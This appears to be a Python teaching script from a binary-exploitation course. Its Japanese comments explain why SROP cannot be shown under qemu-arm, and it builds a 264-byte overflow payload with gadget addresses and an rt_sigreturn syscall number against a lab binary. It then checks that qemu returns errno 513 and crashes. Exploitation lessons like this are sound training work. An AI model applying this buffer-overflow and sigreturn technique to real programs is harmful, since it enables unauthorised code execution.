"""SROP は qemu-arm では実演できない（Lv14・理由つき SKIP）。

aarch64 Lv14 / x64 の SROP と対になる講義。armhf では `r7 = 173 (rt_sigreturn)` で
`svc #0` を撃つところまでは組めるが、**qemu-user が `rt_sigreturn` を自分で処理**して
しまい、こちらが積んだ `rt_sigframe` を読まない。

**実測（この段階が確かめること）**: `-strace` に
`rt_sigreturn((nil)) = -1 errno=513 (Successful exit from sigreturn)` が出て、その後に
SIGSEGV で落ちる。ネイティブの ARM32 なら通るはずだが、この箱では確かめられない。
フレームのオフセットは `sigframe_dump_armhf.c` で測れる（`uc_mcontext`=uc+20、
`arm_pc`=uc+92、`arm_cpsr`=uc+96）。
"""
import subprocess

from armhfqemu import LIB, QEMU
from pwn import ELF, p32

from .common import *

REASON = "qemu-arm が rt_sigreturn を自分で処理し、積んだ rt_sigframe を読まない（errno=513 → SIGSEGV）"
SIGRET = 173


def run() -> bool:
    elf = ELF(binary("hello_armhf_win"), checksec=False)
    s = elf.symbols
    payload = flat_arch(b"A" * 264,
                   p32(s["armhf_pop_syscall"]), p32(0), p32(0), p32(0), p32(SIGRET),
                   p32(s["armhf_svc_continue"]))
    # armhfqemu と同じ QEMU / sysroot / env={} を共有する（PATH 依存と二重管理を無くす。T430）。
    cmd = [QEMU, "-strace", "-L", LIB, binary("hello_armhf_win")]
    try:
        cp = subprocess.run(cmd, input=payload, capture_output=True, timeout=30, env={})
    except subprocess.TimeoutExpired:
        log.failure("qemu-arm -strace が 30 秒でタイムアウトした")
        return False
    err = cp.stderr.decode(errors="replace")

    # qemu のバージョンで strace 表記が微修正されても崩れないよう、
    # rt_sigreturn 呼び出し（513 / ERESTART）と SIGSEGV 終了の両方で判定する（T164）。
    sigret_seen = "rt_sigreturn" in err and ("513" in err or "ERESTART" in err)
    segv_seen = cp.returncode in (-11, 139) or "SIGSEGV" in err
    hit = sigret_seen and segv_seen
    log.info(f"qemu の rt_sigreturn: sigreturn={sigret_seen} segv={segv_seen} (rc={cp.returncode})")
    if hit:
        log.success(f"SROP は qemu では実演できないことを確認（{REASON}）")
        return True
    log.failure("rt_sigreturn が qemu 側で処理されなかった（この SKIP の根拠が崩れた）")
    return False
